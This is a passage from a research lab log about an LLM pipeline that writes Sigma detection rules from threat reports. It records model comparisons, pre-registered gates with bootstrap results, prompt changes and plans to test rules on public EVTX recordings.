thinks by default, part 1), any other gets `reasoning_effort: "none"` (part 1: the field that turns it off). Each call
records whether thinking was allowed and its thinking size (the `reasoning` field, counted with our tokenizer, in
`thinking_tokens`); each run records the model and the stages (`run_config`). The model is chosen per run with
`OLLAMA_MODEL=qwen3.6:latest` on the command line (`.env` unchanged). The answer limit stays 16,384 (it now includes
the thinking — part 2 shows how close answers come).
**Runs (the preflight's 2 reports, seed 7, `--no-web-enrich`, one request at a time, the Spark checked idle first):**
(a) qwen3.6, thinking off everywhere (`OLLAMA_THINK_STAGES=` empty); (b) qwen3.6, thinking on in `attack_vector`,
`analysis`, `generation`; reference: qwen3-coder on the same 2 reports — the smoke of C51's preflight
(`smoke-20261016T033407Z.jsonl`, today's pipeline). ~28 requests.
**Measured, per step (`eval/model_probe_table.py`, new, tests first):** requests, prompt tokens, answer tokens,
thinking tokens, seconds, answers cut at the limit, failed requests; per report: rules and valid rules. **Not read as
quality** (2 reports). **Decides:** whether a 60-report run with thinking is reasonable (time, the answer limit, the
Spark), and the plan of that run.
**Built (tests first, seen to fail; the "unset sends nothing" test held throughout):** `thinking_stages()` and the
per-call setting in `OllamaLLMClient.generate` (`extra_body: {"reasoning_effort": "none"}` for unlisted stages;
`thinking_allowed` and `thinking_tokens` — the `reasoning` field counted with our tokenizer — recorded per call;
`telemetry.current_stage()`); `run_config` records `thinking_stages`; `eval/model_probe_table.py` (per-step table).
Tests: `test_thinking_stages.py` 6, `test_model_probe_table.py` 2; **917 pass**. The reference (qwen3-coder on the 2
reports, C51's preflight smoke) is copied to `eval/results/probe_qwen36_ref_qwen3coder.jsonl`.

## 2026-10-16 — qwen3.6 probe, part 2: result (2 reports; sizes and time, not quality)

Runs 08:10–08:37, one request at a time, the Spark idle before: `probe_qwen36_off.jsonl` (thinking off everywhere),
`probe_qwen36_think.jsonl` (thinking on for attack_vector, analysis, generation); reference
`probe_qwen36_ref_qwen3coder.jsonl`. `eval/model_probe_table.py`:

| | qwen3-coder | qwen3.6 off | qwen3.6 think |
|---|---|---|---|
| seconds, 2 reports | 252 | 401 (1.6×) | 1,179 (4.7×) |
| requests / failed / cut | 12 / 0 / 0 | 12 / 0 / 0 | 14 / 0 / 0 |
| rules; first rule parses | 6; 2/2 | 8; 2/2 | 8; 1/2 |
| thinking tokens per request | – | – | AV 4,414–7,067; analysis 5,593–6,049; generation up to 8,236 |
| longest answer (incl. thinking) | 2,339 | 3,487 | 10,395 |

**Reading (2 reports — sizes and time only):** with thinking off, qwen3.6 sends requests of today's size and is ~1.6×
slower; with thinking on in the three steps, each of their answers carries 4–8k tokens of thinking, the longest
reaches 10,395 of the 16,384 limit, and a report takes ~4.7× as long (estimate for 60 reports: ~3–3.5 h off, ~9–10 h
on). Risk for a thinking run: answers over 16,384 would be cut (retried twice, then lost), penalising the thinking
arm — so a thinking run needs a higher limit for the thinking steps. The Spark answered throughout.
**User (after part 2):** a full run with **thinking on only** (no separate thinking-off run); **answer limit 32,768 for
the thinking steps only** — built: `THINKING_OUTPUT_TOKEN_LIMIT = 32768` used when a call's stage may think, 16,384
otherwise and whenever `OLLAMA_THINK_STAGES` is unset (tests first, 2 new, seen to fail; 919 pass); 30,000 + 32,768 <
131,072. The user asked whether rule writing needs thinking ("the rule writing is not an issue on the qwen3"); my
advice: leave it off — the errors arise before it (the guess, the log-source pick, the techniques; the writer follows
the pick 53 of 58 and its rules are valid 58–60 of 60), and in part 2 it took 559 of the 1,179 seconds — pending the
user's word.

## 2026-10-16 — qwen3.6 with thinking: the full run's plan (tuning set) — fixed before the run

**User:** thinking on for **the attack vector and the analysis** (rule writing left off, on my advice); answer limit
32,768 for those two steps; decision rule **"better and no harm"**; thinking-on only (no thinking-off run).
**Arm:** today's `main` (`0ad393a`) in a frozen worktree `../SigmaAssistant-q36` (data links incl. `data/tokenizer`),
`OLLAMA_MODEL=qwen3.6:latest`, `OLLAMA_THINK_STAGES=attack_vector,analysis`; the 60 tuning cases (`--sample 60 --seed
0 --no-web-enrich`), `run_resilient`, one request at a time, detached (nohup, own session) → `q36think_tuning60.jsonl`.
**Reference (no extra run):** `c51_tuning60` — the same pipeline on `qwen3-coder:30b` (since `abd2871` `main` only
added, for qwen3-coder, a behaviour-identical refactor and settings that do nothing when unset), same server state
(restart 10-13 15:51; context 131,072). Disclosed: another day, one run each.
**Decision rule — switch the pipeline's model to qwen3.6 with thinking (AV, analysis) only if both hold**
(`compare_arms.py --manifest`, paired, bootstrap 10,000, seed 0; qwen3.6 − qwen3-coder):
1. **Better:** at least one of **S3u, S5u, S5vu, S4, S1** higher with its 95% CI **entirely above 0**;
2. **No harm:** none of them lower with its 95% CI **entirely below 0**.
Otherwise the pipeline stays on qwen3-coder, and the run is reported as the model comparison.
**Reported, not deciding:** P, Pany, the rest of `compare_arms.py`; `diagnose_logsource.py` (buckets, follows the guess,
guess right, guess on the menu); thinking tokens per step, answers cut at the limit, failed calls, seconds and tokens
per report (`model_probe_table.py`). Expected time ~6–6.5 h (from the probe; an estimate).
**When:** after the preflight in the worktree (with these settings), the Spark checked idle, on the user's go.
**Preflight 1 (in the worktree, with the run's settings): failed at the tests** — 1 of 919:
`test_probe_determinism.py::test_the_probe_sends_exactly_what_the_pipeline_sends` assumes `OLLAMA_THINK_STAGES`
unset, and the preflight runs the tests in the run's environment. Fix, tests only: `tests/conftest.py` unsets it for
every test (the thinking tests set it themselves) — 919 pass with and without the setting in the shell. **Worktree
moved to `8cad7ea`** (`backend/` and `eval/` identical to `0ad393a`: the run's code is unchanged). Noted: before the
preflight another user's model (`glm-4.7-flash`) was loaded but idle (GPU 0%); ours replaced it.
**Preflight 2 passed** (worktree `8cad7ea`, the run's settings): tunnel; model `qwen3.6:latest`; context 131,072; 919
tests; smoke CITABLE — 2 reports in 708 s, thinking in AV (up to 7,067 tokens) and analysis (up to 6,049), none in
generation (its longest answer 2,245), no cut or failed call, both first rules parse. Estimate for 60 reports: ~6 h.
**Started 2026-10-16 09:23** (user: "push it and start the run"): the Spark idle (GPU 0%; `qwen3.6:latest` loaded by our
preflight), detached (nohup, own session; PPID 1), `run_resilient` passes the environment on (`dict(os.environ, …)`).
First row 09:30: model `qwen3.6:latest`, thinking `['analysis', 'attack_vector']`, code `8cad7ea`; 7 requests, thinking
3,552 (AV) and 7,448 (analysis) tokens, nothing cut or failed, 430 s.
**Progress note 2026-10-16 13:24 (counts only, no score read):** 34/60, 0 errors, 0 failed calls. **The analysis
step's thinking ran to the 32,768-token limit with no answer** in 2 reports — `ad7085ac` (report 30) and `9a2d8b3e`
(report 34; the case whose qwen3-coder analysis is also cut in some runs, #7) — 32,764 / 32,761 thinking tokens on each
of the 3 attempts, ~540 s per attempt, ~30 min of continuous generation per report; their analysis is lost (scored
as is: a model failure). At temperature 0 the retries repeat the same thinking, so they cannot help. Also: one
rule-writing answer (no thinking) reached 16,384 once, the next attempt finished. User: "let it finish. Report 34 has
always been an issue." **For later, only if qwen3.6 with thinking is kept:** a cap on the thinking itself, and no retry
after a cut at temperature 0 (which would also save time with qwen3-coder).
**Stopped 2026-10-16 15:09 by the user ("I need to go. We will resume later"):** the run's process group was ended
(`kill -TERM`); **44/60 rows saved**, all readable, 0 errors; case 45 was in progress and not written. **Resume:** the same
command in `../SigmaAssistant-q36` (`8cad7ea`) with `OLLAMA_MODEL=qwen3.6:latest
OLLAMA_THINK_STAGES=attack_vector,analysis`, detached; it resumes at case 45. Check the server state first (a restart
or a settings change starts a new segment, recorded).
**Resumed 2026-10-16 23:37** (user back on the VPN): server state unchanged since the run started (restart 10-13
15:51; Ollama 0.34.1; `qwen3.6:latest` `07d35212591f`; same settings), the Spark idle; tunnel rebuilt; the same command,
detached; it resumes at case 45 (44 saved).

## 2026-10-17 — qwen3.6 with thinking: result — fails "no harm"; the pipeline stays on qwen3-coder

**Run:** `q36think_tuning60` (`8cad7ea`, `qwen3.6:latest`, thinking in AV + analysis), 60/60, 0 errors, 0 failed calls,
**CITABLE**; one server state; stopped by the user at 44 and resumed (logged); finished 2026-10-17 01:22.
**Decision rule** (`compare_arms.py --manifest` vs `c51_tuning60`, qwen3-coder; paired, bootstrap 10,000, seed 0;
qwen3.6 − qwen3-coder):
- **Better:** **S4 +0.112 [+0.035, +0.203]** — holds (one score above 0).
- **No harm:** **S3u −0.217 [−0.333, −0.100]**, **S5u −0.150 [−0.251, −0.055]**, **S1 −0.083 [−0.150, −0.017]** — three
  CIs entirely below 0 → **fails**. S5vu +0.011 [−0.046, +0.069].
**→ Per the plan, the pipeline stays on `qwen3-coder:30b`.**
**Reported, not deciding:** P 0.400 → 0.250 (−0.150 [−0.267, −0.033]); Pany 0.533 → 0.350; S3 −0.192; S5 −0.098 [−0.197,
−0.003]; **ATT&CK precision S4prec 0.129 → 0.221 (+0.093 [+0.024, +0.172])**, techniques listed per case 8.5 → 5.8,
lists of exactly 10 78% → 25% — qwen3.6 tags fewer, more precise techniques (Tgold, gold listed, 0.500 → 0.452, CI across
0); first rules that parse 60 → 55 of 60; seconds per report 178 → 449 (2.5×); tokens +22,646.
**Why the log source fell (post-hoc):** (1) **the analysis's thinking ran to the 32,768 limit on every attempt in 5
reports** (`ad7085ac`, `9a2d8b3e`, `05164d17`, `32b5db62`, `a62298a3`) — 15 cut answers, the analysis lost; 7 reports had
no log-source pick; the analysis step took 14,322 of the run's 26,893 seconds; (2) **but not only that**: on the 53
reports where qwen3.6's analysis did give a pick, its first rule's log source was exact in **12**, qwen3-coder's in **23**
(an ad-hoc count, not a committed tool — for explanation only). `diagnose_logsource.py`: rule category right 20 of 52
scored (qwen3-coder 28 of 60); the analysis still follows the guess in 39 of 47.
**Reading:** on this task and these prompts (tuned on qwen3-coder), the newer model with thinking writes worse
log sources and detection fields and fewer valid rules, runs 2.5× longer, and its thinking can run away on long reports;
it is better only at choosing ATT&CK techniques. The prompts were not adapted to it (disclosed: a model change with
prompts tuned for the old model favours the old model). **Next:** the web run, on qwen3-coder.

## 2026-10-17 — Change 52: the answer limit 32,768 for every step, and a cut analysis salvaged — design, fixed before the code

**User:** "we can extend that limit a little bit, the spark before was receiving 3 request a time, ones with 96k
tokens. Also, it had a problem on the firmware that Francis solved" (the lab's firmware fix, as told by the user) —
"raise the limit and add the salvage, keep one request [at a time]".
**Why (post-hoc, 10 runs 2026-10-05..17):** answers cut at the limit are almost all the analysis step (an exhaustive
indicator list written first, CH6 6.6); with qwen3-coder the analysis was lost (every attempt cut) in 3 reports in 9
runs (`9a2d8b3e`; `70761fe8`, `b7155193` in the old web run), with qwen3.6's thinking in 5 more.
**1. Limit:** `OUTPUT_TOKEN_LIMIT` 16,384 → **32,768** for every step (the thinking steps' limit was already 32,768).
The limit (Change 24) was set against answers that never end; the loop seen then (invented sub-techniques) is now
capped by Change 32's ten-technique limit. An answer that fits today is unchanged; a cut one gets twice the room; a
runaway one costs twice the time. 30,000 + 32,768 < 131,072. Retries after a cut stay (2) — in 2 reports a retry
finished where the first attempt was cut.
**2. Salvage (analysis step):** when every attempt is cut (`OutputLimitReached`), code reads the last attempt's
answer up to its last complete value — every complete top-level field and the complete items of a list cut midway —
instead of discarding it (the web digest already keeps the complete items of a cut answer). Missing fields stay
empty, as for any failed call. Recorded in the row (`analysis_salvaged`: which fields were kept, how many
indicators). **Limitation, stated:** the answer lists indicators first, so a cut inside that list keeps only finished
indicators — the techniques and log source after them are still lost; reordering the answer (Idea A) stays parked.
**Measured:** in the next runs (from the web run on), answers cut and analyses lost or salvaged per run, against the
10 runs above. Tests first; offline.
**Next, separate change (user: "Do we really need so much indicators?"):** post-hoc on `c51_tuning60` (the
pipeline's own `indicator_use` record): 1,682 indicators listed, **479 (28%) used by any rule**; hashes 149 → 9 used,
IPs 68 → 3 — a prompt change asking for the indicators a rule could use, its own design and run.
**Built (tests first, seen to fail):** `OUTPUT_TOKEN_LIMIT = 32768` (four tests that pinned 16,384 updated to the new
value first); `base_stage.salvage_json` (the text up to its last complete value, open lists/objects closed; strings,
escapes and Windows paths handled — a test holds each); `AnalysisStage` uses it when every attempt is cut
(`OutputLimitReached`), records `extraction.salvaged` (fields kept, indicators); the row records `analysis_salvaged`
(`DIAGNOSIS_FIELDS`). Tests: `test_analysis_salvage.py` 8. **Suite: 927 pass.** The salvage changes nothing for an
answer that finishes; the limit changes nothing for an answer under 16,384 tokens.

## 2026-10-17 — Change 53: ask for the indicators a rule can use — design and run plan, fixed before the code

**User:** "Do we really need so much indicators?" → "design the indicator change"; **no cap** (the model decides; code
records), reference **`c51_tuning60`** (no extra run).
**Why (post-hoc, `c51_tuning60`, the pipeline's own `indicator_use` record):** 1,682 indicators listed in 60 reports
(median 23.5, max 101), **479 (28%) used by any rule**; used per report ~3–16 however many are listed; hashes 149 → 9
used, IPs 68 → 3, "other" 118 → 10. The experts' rules for the 60 tuning reports match a hash field in **0**, an IP field
in **1**, a domain/hostname field in 11. The analysis prompt asks to "Extract ALL threat indicators … BOTH explicitly
mentioned AND implicitly referenced", lists them first, and long lists are what overflow (CH6 6.6).
**Change (branch `c53-indicators` off `main`; `COMBINED_ANALYSIS` part 1 only):** "Extract ALL threat indicators from
the text" and "Be thorough - extract BOTH explicitly mentioned AND implicitly referenced indicators" become: *extract
the threat indicators a detection rule could match on — the attacker activity the text shows; list only what the text
shows, not indicators you infer it implies, each distinct value once; behaviour first (processes, command lines, file
paths, registry keys, URLs and request paths, domains, services); file hashes and IP addresses are rarely what a
detection rule matches — list them only when the text gives nothing else for that part of the attack.* Unchanged: the
type list, the four fields per indicator, the exclusion and attack-vector paragraph, parts 2–3, the answer's order.
**Run:** one run, a frozen worktree of the branch, the 60 tuning cases, `--sample 60 --seed 0 --no-web-enrich`, one
request at a time, detached → `c53_tuning60.jsonl`. **Reference `c51_tuning60`**: the same pipeline before Change 52
— which can only change answers cut at 16,384: in `c51` that is **1 report (`c601f20d`, one analysis attempt cut, the
retry finished)**, disclosed.
**Gate — keep Change 53 if both hold** (`eval/indicator_counts.py`, new, tests first; `compare_arms.py`, paired,
bootstrap 10,000, seed 0):
1. **Mechanism:** median indicators listed per report **≤ 17** (75% of the reference's 23.5) **and** the share used by
   a rule **above 28%**.
2. **No harm:** none of **S3u, S5u, S5vu, S1, S4** lower with its 95% CI entirely below 0.
**Reported, not gating:** hashes and IPs listed; indicators by type (listed → used); analyses cut / lost / salvaged
(and `9a2d8b3e`); seconds and tokens per report; prompt sizes of generation and review.
**Expectation, written before:** shorter lists and a higher used share; S5vu within noise (the risk: an indicator the
rule writer would have used is no longer listed).
**Measure committed** (`eval/indicator_counts.py`, tests first, 2): on `c51_tuning60` — listed **1,690** (median 23.5 per
report), used **479 (28%)**, hashes + IPs 217. (The design's 1,682 summed `indicator_use.given`; the tool counts the
list itself — the committed figure. The gate's thresholds are unchanged.)
**Built** on `c53-indicators` (`9fb59bd`, off `b2a7554`): the two sentences replaced as designed ("Extract ALL threat
indicators" → what a rule could match on, only what the text shows, each value once, behaviour first; "Be thorough …
implicitly referenced" → hashes and IPs only when nothing else); tests first (`test_change53_indicators.py`, 3: 2 seen to
fail, 1 holds what must not change); **932 pass**; no existing test pinned the old wording. `backend/` differs from
`main` only in `prompts.py` part 1.

**2026-10-17 — before Change 53's run: does "only what the text shows" lose the expert's outside knowledge?**
User: the experts' rules use knowledge that is not in the report — will the new wording cut it off; should an agent
bring it? **Measured (post-hoc, `eval/indicator_provenance.py`, tests first, 2; `c51_tuning60`; defanging, case,
whitespace and doubled backslashes ignored):** indicators **in the report** — listed 1,594, used by a rule 462, used
and matching an expert value **65**; **not in the report** (the model's own additions) — listed 88, used 17, used and
matching an expert value **2** (both in one report, variants of a command the report gives). The "implicitly
referenced" path carried almost none of the expert's outside knowledge; the wording's cost on that path is ~2
matches in 60 reports. The outside knowledge (57–71% of the experts' values are not in the reports, CH6 6.5c) needs
its own channel, labelled as not from the report: the web search (Change 45; its run follows) is one; a step that
adds the model's own knowledge of the technique or tool, marked and checked, would be another. **Preflight (Change 53
worktree `9fb59bd`): passed** — tunnel, model, context 131,072, 932 tests, smoke CITABLE.
**Change 53 run started 2026-10-17 11:48** (user: "push it and start the run"): the Spark idle, detached (nohup, own
session), qwen3-coder (no thinking or model setting in the environment). First row 11:52: code `9fb59bd`, model
`qwen3-coder:30b`, thinking None; 7 requests, nothing cut or failed, 156 s.

## 2026-10-17 — Change 53 run: result — the mechanism works; "no harm" fails narrowly on S5u → not merged (per the plan)

**Run:** `c53_tuning60` (`9fb59bd`, qwen3-coder), 60/60, 0 errors, **0 answers cut**, 0 failed calls, **CITABLE**;
11:48–15:04, one request at a time, detached, no interruption.
**Gate 1 — mechanism (`indicator_counts.py`): passes.** Indicators listed 1,690 → **1,130**; median per report 23.5 →
**12.5** (≤ 17 required); used by a rule 479 → 439, **share 28% → 39%** (> 28% required); hashes + IPs 217 → 123.
**Gate 2 — no harm (`compare_arms.py` vs `c51_tuning60`, paired, bootstrap 10,000, seed 0): fails.** **S5u −0.043
[−0.084, −0.006]** — CI entirely below 0; S3u −0.017 [−0.050, +0.000]; S5vu −0.015 [−0.044, +0.012]; S1 −0.017 [−0.050,
+0.000]; S4 −0.012 [−0.057, +0.022]. **Per the plan, Change 53 is not merged** (branch `c53-indicators` kept as record).
**Reported, not gating:** P +0.033 [+0.000, +0.083]; **Pany +0.067 [+0.017, +0.133]**; S5 −0.038 [−0.080, −0.002]; S5v
−0.006; Tgold 0.500 → 0.429 [−0.167, +0.000]; rules 4.38 → 4.42; seconds +17 [−33, +94]; tokens −2,187 [−4,644, +293].
`indicator_provenance.py`: used and matching an expert value — in the report 66 (c51: 65), not in the report 3 (c51:
2): **the indicators that reach the experts' values were all kept**. **Report 34 (`9a2d8b3e`):** 33 indicators, a
2,996-token answer (c51: 101 indicators, 6,871 tokens), one attempt, not cut. `diagnose_logsource.py`: rule category
right 27/59.
**Context for the S5u result (not a reason to override the gate):** S5u across runs of today's pipeline on these
reports — `c48B` 0.273, `c50` 0.351, `c51` (the reference) 0.349; C53 0.306; two identical runs have differed by 0.086
(CH7 50). A single run cannot tell a 0.04 dip from noise; the plan's rule treats a CI below 0 as harm, and it is.

## 2026-10-17 — Change 53 merged into `main` (user's decision, against its gate)

User: "I want to keep it, the detection fields was worse by a minimum, it could be just because of the run. It helped
more of the indicators to be used by the rules, we don't need too many indicators to begin with. What if that helped
with the qwen3.6 as it doesn't have to take into account too many indicators." **Merged `9924c79`** (no file touched by
both sides since `b2a7554`); **934 tests pass**. Recorded as **kept against its gate**: the pre-set rule (S5u CI
entirely below 0 = harm) was not met — S5u −0.043 [−0.084, −0.006] — and that dip is disclosed, not argued away; the
user's reasons are the single-run noise (S5u spans 0.273–0.351 across runs of the same pipeline on these reports),
the mechanism (lists halved, used share 28% → 39%, expert-matching indicators all kept, no cut answers) and the design
(fewer, more useful indicators to check in the assistant). **Claimed:** shorter lists, a higher used share, no answer
cut. **Not claimed:** no harm. The user's hypothesis — shorter lists may reduce qwen3.6's runaway thinking — is noted
for a later model test. CH4 (the analysis row: Changes 52, 53) and CH6 6.5j updated. Every run from here includes it.

## 2026-10-17 — The web run, redone on today's pipeline: plan — fixed before the run

User: order 48 → 50/51 → 45 (web) → the model test came first (stay on qwen3-coder) → "Lets draft the web run";
reuse the old web rows? No: `c45B` (45/60) ran on `46da793` — one-call digest, no ceiling, without Changes 48, 51, 52,
53 — so B − A would mix web search with five other changes; it stays as a record of an incomplete attempt.
**A — web off: `c53_tuning60` as it is** (no extra run): its `backend/` and `run_eval.py` are identical to `main`'s
(`git diff 9fb59bd main`: empty); same server state (restart 10-13 15:51; context 131,072).
**B — web on, from the saved answers:** today's `main` in a frozen worktree `../SigmaAssistant-web`; `--sample 60 --seed 0
--web-snapshots <repo>/eval/web_snapshots/tuning60.jsonl` (SHA-256 `d9f72b9c…4ecc14`, unchanged since 10-06; rule pages
dropped in the evaluation; **no live search, so no API limit applies**) → `web_tuning60.jsonl`; one request at a time,
detached. The web digest in pieces of ≤ 16,000 tokens (Change 49).
**First, a 2-report web trial** on the first two tuning cases (`--limit 2`, scratch output) to check the web path end to
end (pieces, ceiling, digest record); the saved file's coverage of the 60 cases is checked before the run.
**Primary, mechanism, guards and gate — exactly as fixed on 2026-10-06** (no score of that attempt was ever read):
primary **S5vu** B − A; mechanism (`web_effect.py`): the human values the report lacks that the first rule has, A vs
B, and the web strings used; guards S4, S4p, S3u, S5u, S1, S3, S5, S5v, rules, time, tokens, the digest's record,
**leaks** (kept pages holding the gold id; expected 0 — if any, also reported without those cases). **Gate:** S5vu B − A
> 0, the mechanism higher in B, and neither S3u nor S1 lower with a 95% CI entirely below 0. If it fails, the web stage
stays in the assistant as context for the analyst, without a claim of better agreement; the evaluation's default stays
`--no-web-enrich`. **Disclosed:** pages searched in October 2026 for older reports — an upper bound for a new report.
**Coverage of the saved answers:** all 60 tuning reports' queries (`build_web_snapshots.stage_queries`) are in
`tuning60.jsonl` — 55 distinct queries, all with results, none an error. **Worktree** `../SigmaAssistant-web` at
`4d1c7cc`, 934 tests pass. **2-report web trial passed** (`web_trial_2.jsonl`, one request at a time, the Spark idle):
`17ce9373` — 4 of 5 pages kept, 1 digest piece (11,151 tokens), 3 items kept / 8 dropped; `c5a178bf` (Slingshot) — 4 of 5
kept, 2 pieces (15,036 and 12,862 tokens; its first page split into parts), 14 kept / 10 dropped; no rule page, no cut,
refused or failed call; both first rules parse; 162 s and 406 s. The largest request 15,072 tokens.
**Web run (B) started 2026-10-17 16:32** (user: "push it and start the run"): another user's `glm-4.7-flash` was loaded
but idle (GPU 0%, its keep-alive ending within seconds), so starting interrupted no one. Detached (nohup, own
session). First row 16:35: code `4d1c7cc`, `qwen3-coder:30b`, web on, saved answers' SHA-256 `d9f72b9c2a43…` (matches
the plan); 8 requests, 1 digest piece, 3 items kept, nothing cut, refused or failed, 161 s.

## 2026-10-18 — The web run: result — the mechanism does not show; web search not claimed to improve the rules

**Run B:** `web_tuning60` (`4d1c7cc`, qwen3-coder, saved answers `d9f72b9c…`), 60/60, 0 errors, 0 answers cut; 16:32–20:37,
one request at a time, detached, no interruption; **107 web-digest requests, the largest 15,987 tokens** — the kind of
step that halted the Spark three times ran without trouble in pieces. **Two requests refused at the 30,000 ceiling**,
both the review of one report (`70761fe8`, SocGholish DNS: 31,213 and 31,569 tokens — its rules are long); not sent,
its 3 rules stay unreviewed.
**Validity:** `summarise.py` first said NOT CITABLE — its gates counted the refused calls as "failed" and "without token
data". Fix (tests first, 2: one seen to fail, one holds that a real failure still fails): the gates read the row's
calls and leave out refused ones, as the stop rule has since Change 49 (a refusal is a finding about the pipeline,
logged as such before any run). After it: **CITABLE**; the verdicts of `c51`, `c53`, `q36think` unchanged. 936 pass.
**Gate (as fixed 2026-10-06), B − A against `c53_tuning60` (identical pipeline, web off):**
1. **S5vu +0.010 [−0.022, +0.045]** — higher in B (the gate asks > 0): holds.
2. **Mechanism (`web_effect.py`)** — the human values the report lacks that the first rule has: **A 6 (3 cases), B 4 (3
   cases)**; per case more in B in 2, fewer in 3 — **not higher in B: fails**.
3. S3u +0.017 [+0.000, +0.050]; S1 0.000 — neither lower: holds.
**→ The gate fails on the mechanism. Per the plan, the web stage stays in the assistant as context for the analyst,
without a claim of better agreement; the evaluation's default stays `--no-web-enrich`.**
**Reported:** the web kept 978 strings in 47 of 60 cases (916 new to the report); rules used 28 of them in the first
rule (12 cases) and 167 in any rule (22 cases); of the 173 human values the reports lack, the kept pages offered 16;
**leaks 0**. P, Pany unchanged; S5u −0.008 [−0.058, +0.035]; S4 +0.025 [−0.028, +0.074]; S4p −0.026; rules 4.42 → 4.52;
seconds +49 [−38, +115]; **tokens +30,663 per report** [+23,611, +38,849] (+55%).
**Reading:** the search brings many new strings, and the rules do use some, but they are rarely the ones the human
expert used (16 of 173 offered, 4 found by first rules vs 6 without web) — on this benchmark, web search adds content,
not agreement. It stays useful as context the analyst can read (pages, findings, rule pages found), the reason the
user kept it in the assistant on 2026-10-06.

## 2026-10-19 — Why qwen3.6 had better ATT&CK but a worse log source (post-hoc reading of `q36think_tuning60`)

User asked why. **Post-hoc, not a pre-registered measure** (per-field counts from `diagnose_logsource.py`; the pick
distribution and product mismatches from ad-hoc queries of the saved rows):
- **The category is not the main gap:** the analysis's top pick has the gold's category in 24 of 60 (qwen3-coder 26).
  Its picks are closer to the experts' mix — process_creation 27 (experts 24, qwen3-coder 37), file_event 5 (experts 7,
  qwen3-coder 0) — qwen3-coder's over-use of process_creation pays off because it is the experts' most common choice.
- **What lowered S3u:** (1) 8 reports with no scored first rule (5 analyses lost to runaway thinking; invalid first
  rules); (2) **the product field** — right in 29 of 52 scored rules (qwen3-coder 40 of 60): in 6 rules qwen3.6 wrote
  `product: (none)` **literally** (the tables' word for "leave empty", which qwen3-coder does not copy), and it named
  vendor products (`iis`, `barracuda_esg`).
- **ATT&CK:** fewer techniques (5.8 vs 8.5) with higher precision (0.221 vs 0.129); exactly-10 lists 25% vs 78%.
- **Invalid rules:** 4 of 5 are writing mistakes in rule writing, which was not thinking — broken YAML (2) and Sigma
  modifiers that do not exist (`|in`, `|eq`).
**Reading (interpretation):** the prompts' conventions were tuned on how qwen3-coder reads them; a coding model is more
exact with YAML and Sigma's vocabulary; thinking helps the ATT&CK mapping. Possible fixes if the model is revisited
(not built): read `(none)` as empty in code (as for the service, Change 25), a thinking budget, Change 53's shorter
lists, or qwen3.6 for the analysis and qwen3-coder for rule writing (blocked by the Spark's one loaded model).

## 2026-10-19 — Testing rules on recorded logs: the plan, and the two public EVTX collections downloaded

**User (2026-10-19):** "focus a lot on the possibility to test the sigma rules on real environments … maybe I don't need
to recreate the attacks on my metasploit pro"; the professor's three questions (is Zircolite trustworthy; are these
recordings tied to vulnerabilities/PoCs or only to ATT&CK; can Metasploit Pro really be used); "push it and do the two
downloads".
**Plan (memory `real-log-testing-plan`; to the action plan when the work starts):** (1) inventory the recordings and
match them to our 303 reports; (2) tools cross-checked — Zircolite (own Python 3.14 environment, approval pending) and
our validated matcher (`eval/rule_matcher.py`, 132/136 on SigmaHQ's recordings) with an EVTX reader — both first on
SigmaHQ's recordings with known answers; (3) measures, fixed before any run: report-level hits where a recording
matches a report (a pair counts only if **the expert's rule fires** on it), noise (unrelated recordings each rule fires
on, ours vs the experts'), technique-level hits (descriptive); (4) what each lets the thesis claim.
**Found before downloading (repos' public file trees and README; ad hoc — to be redone with a committed tool):** the
recordings are mostly ATT&CK-technique level, but **11 of our 303 reports** have recordings of the same CVE
(PrintNightmare 5, WSUS CVE-2025-59287 2, CVE-2020-1048 2, CVE-2021-42278/42287 2, Zerologon 1; 2 of the 11 in the
tuning set).
**Downloaded** (shallow clones into `data/evtx/`, gitignored — added to `.gitignore`; nothing in them is run):
- `EVTX-to-MITRE-Attack` (mdecrevoisier, **CC0-1.0**) at `4748560` (2026-05-21): **293 .evtx**, 77 MB on disk;
- `EVTX-ATTACK-SAMPLES` (sbousseaden, **GPL-3.0** — kept out of the repository) at `4ceed2f` (2023-01-24): **278 .evtx**,
  66 MB on disk.
(The sizes quoted to the user beforehand, 3 MB and 6 MB, were GitHub's compressed repository sizes — corrected.)

## 2026-10-19 — Recorded-log testing, step 1: inventory and matching (identifiers only)

`eval/evtx_inventory.py` (tests first, 3, seen to fail): per recording — collection, top folder, CVE and ATT&CK
technique IDs in the path, plus CVEs a collection's README table ties to a name in the file name; our reports' CVEs
(gold rule title, tags, references) and techniques (tags); matches by CVE (report-level candidates) and by technique
or its parent (technique level). Details in `eval/results/evtx_inventory.json`; counts only reported. 939 tests pass.
**Result:** EVTX-to-MITRE-Attack 293 recordings (7 with a CVE, 279 with a technique ID); EVTX-ATTACK-SAMPLES 278 (7
with a CVE, 1 with a technique ID — its folders name tactics, not techniques). Our 303 reports: 172 name a CVE, 232
carry technique tags. **Matched by CVE: 12 reports (2 in the tuning set), 7 distinct CVEs** (1 recording for 4 of them,
2 for 3, 3 for 5); matched by technique: 127 reports (23 tuning). (The ad-hoc count before the download said 11; this
committed figure is 12.) **Next:** a fair pair needs the gold rule to fire on the recording — that needs an EVTX
reader (our matcher) and/or Zircolite, both validated first on SigmaHQ's recordings with known answers (approval
pending); our pipeline's rules exist for the 2 tuning reports — the other 10 would need a 10-report run.

## 2026-10-19 — Zircolite installed (setup check only, not a result)

**User:** Zircolite rather than our own matcher for recorded-log testing ("for the thesis then we need to defend that
too"). The user installed it with an outside assistant, following Zircolite's own documented method; this log records
what was installed and what was checked.
**Where and what:** `/Users/dasalgado/Desktop/Projects/Zircolite` (outside this repository) at `c32f2ef`, **Zircolite
4.6.0** (LGPL), its own `.venv` on Python 3.14.6, installed with uv using the project's own dependency override
(its Sysmon/Windows mapping packages still declare `pysigma<2`; the SQLite backend needs pySigma 2 — `uv pip check`
reports exactly those two declared conflicts, which the override is there for). Versions: pySigma 2.0.1,
pySigma-backend-sqlite 2.1.1, pysigma-pipeline-sysmon 2.0.0, pysigma-pipeline-windows 2.0.1, evtx 0.13.1; native
flattening kernel compiled. Evidence (versions, the resolved `uv.lock`, commands, outputs, hashes) is in Zircolite's
`helpers/setup-verification/` (ignored by Zircolite's git). This repository, its Python 3.9 environment and
`data/sigma` were checked unchanged.
**Checks:** Zircolite's own two test fixtures (one expected match each) and one SigmaHQ known-answer case — rerun here
into a scratch folder: rule `proc_creation_win_bitsadmin_download` (`d059842b…`) on its regression recording, with the
`sysmon` + `windows-logsources` mappings → **1 match** (EventID 1, EventRecordID 18463), as its `info.yml` expects
(`match_count: 1`); no error or warning in the log. One case only, and the same recording as one of Zircolite's own
fixtures — it shows the install works, **not** that Zircolite is trustworthy on our rules.
**Next (plan fixed before running):** validate Zircolite on SigmaHQ's regression recordings with known answers (count
